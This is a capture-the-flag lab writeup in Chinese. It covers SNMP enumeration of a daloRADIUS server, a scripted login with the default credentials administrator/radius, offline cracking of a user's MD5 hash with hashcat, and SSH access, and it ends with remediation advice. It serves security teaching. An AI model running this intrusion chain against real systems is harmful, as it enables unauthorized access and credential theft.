# SNMP Service Discovery — Writeup

## 1. 从初始状态枚举服务

以下命令在 AttackBox 攻击沙箱中执行。将 \`TARGET_IP\` 替换为当前实例的靶机 IP：

~~~bash
$ TARGET_IP=10.10.10.10
$ nmap -sC -sV -p 22,80 "$TARGET_IP"
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH
80/tcp open  http    Apache httpd
~~~

TCP 扫描只显示 SSH 和 HTTP。继续检查 UDP 161：

~~~bash
$ nmap -sU -sV -p 161 "$TARGET_IP"
PORT    STATE SERVICE VERSION
161/udp open  snmp    SNMP service
~~~

使用常见的只读 community string 查询系统信息：

~~~bash
$ snmpwalk -v2c -c public "$TARGET_IP" 1.3.6.1.2.1.1
SNMPv2-MIB::sysContact.0 = STRING: operations@underpass.test
SNMPv2-MIB::sysName.0 = STRING: UnDerPass.internal is the only daloRADIUS server in the basin!
~~~

\`sysName\` 指向 daloRADIUS。SNMP 在这里不是登录入口，而是帮助我们确定需要继续调查的业务应用。

## 2. 发现并访问 daloRADIUS

HTTP 首页是 Apache 默认页面。结合刚才得到的应用线索，检查对应目录：

~~~bash
$ curl -i "http://$TARGET_IP/daloradius/"
HTTP/1.1 403 Forbidden
~~~

403 说明该目录存在，但服务器不允许列出目录内容。继续访问 Operator 登录页面：

~~~bash
$ TARGET="http://$TARGET_IP"
$ BASE="$TARGET/daloradius/app/operators"
$ curl -i "$BASE/login.php"
HTTP/1.1 200 OK
~~~

登录页面显示 daloRADIUS 2.2 beta。注意普通用户 Portal 与 Operator 管理界面是不同入口；用户记录和密码属性需要在 Operator 管理界面中查看。

## 3. 使用上游默认 Operator 凭据

当前镜像使用上游 daloRADIUS 2.2 beta 的 MariaDB 初始化 SQL。该 SQL 为 Operator 表插入了默认账户：

~~~text
administrator / radius
~~~

这是上游默认记录，不是目标 Linux 用户的密码。使用浏览器登录，或通过 curl 保留 PHP Session Cookie 并提交表单：

~~~bash
$ curl -sS -c cookies.txt "$BASE/login.php" -o login.html
$ TOKEN=$(grep -oP 'name="csrf_token" type="hidden" value="\K[^"]+' login.html)
$ curl -sS -b cookies.txt -c cookies.txt -L \
    --data-urlencode "operator_user=administrator" \
    --data-urlencode "operator_pass=radius" \
    --data-urlencode "csrf_token=$TOKEN" \
    --data-urlencode "location=default" \
    "$BASE/dologin.php" -o dashboard.html
$ grep -o "daloRADIUS" dashboard.html | head
daloRADIUS
~~~

登录后读取用户列表：

~~~bash
$ curl -sS -b cookies.txt "$BASE/mng-list-all.php" -o users.html
$ grep -oE '.{0,120}svcMosh.{0,300}' users.html
~~~

用户列表包含 \`svcMosh\`，其 \`MD5-Password\` 字段显示一个 32 位十六进制摘要：

~~~text
412DD4759978ACFCC81DEAB01B382403
~~~

这条记录是 RADIUS 用户信息。它与刚才使用的 daloRADIUS Operator 账户不同，不能直接把 \`administrator\` 当作 Linux 登录用户。

## 4. 离线恢复口令

将摘要保存到文件，使用 Hashcat 的 raw MD5 模式进行字典匹配：

~~~bash
$ printf '%s\n' '412DD4759978ACFCC81DEAB01B382403' > svcMosh.hash
$ hashcat -m 0 -a 0 svcMosh.hash /usr/share/wordlists/rockyou.txt
~~~

如果字典仍是压缩文件，先解压再运行。恢复结果：

~~~text
412DD4759978ACFCC81DEAB01B382403:underwaterfriends
~~~

## 5. SSH 登录并读取 User Flag

使用恢复的口令登录 Linux 账户。账户名称大小写敏感：

~~~bash
$ ssh "svcMosh@$TARGET_IP"
svcMosh@10.10.10.10's password: underwaterfriends
$ id -un
svcMosh
$ cat /home/svcMosh/user.txt
TTP{...}
~~~

\`TTP{...}\` 是当前实例的 User Flag 占位符。提交时使用本次靶机实际返回的完整值。

## 6. 关键原理与修复

SNMPv2c 的 community string 类似共享口令；如果使用公开的默认值 \`public\` 并允许任意来源读取，攻击者可能从系统描述、联系信息和名称字段获得内部业务线索。生产环境应限制 SNMP 来源、使用 SNMPv3，并只暴露必要的 OID。

daloRADIUS 的 Operator 默认账户不应在部署后继续保留。RADIUS 用户密码若以可离线验证的 MD5 摘要形式存储，弱口令可能被字典攻击恢复。应使用高熵凭据，并避免在多个身份体系之间复用口令。

## 参考资料

- 0xdf, [HTB: UnderPass](https://0xdf.gitlab.io/2025/05/10/htb-underpass.html)：SNMP 信息发现、daloRADIUS Operator 登录和用户哈希分析。
- [daloRADIUS — pinned upstream version.php](https://github.com/lirantal/daloradius/blob/2777cb880aa738d0efcc6d4c0b1d6483cdcede6a/app/common/includes/version.php)
- [daloRADIUS — default Operator record in MariaDB seed](https://github.com/lirantal/daloradius/blob/2777cb880aa738d0efcc6d4c0b1d6483cdcede6a/contrib/db/mariadb-daloradius.sql#L10187)
- [Hashcat example hashes — MD5](https://hashcat.net/wiki/doku.php?id=example_hashes)
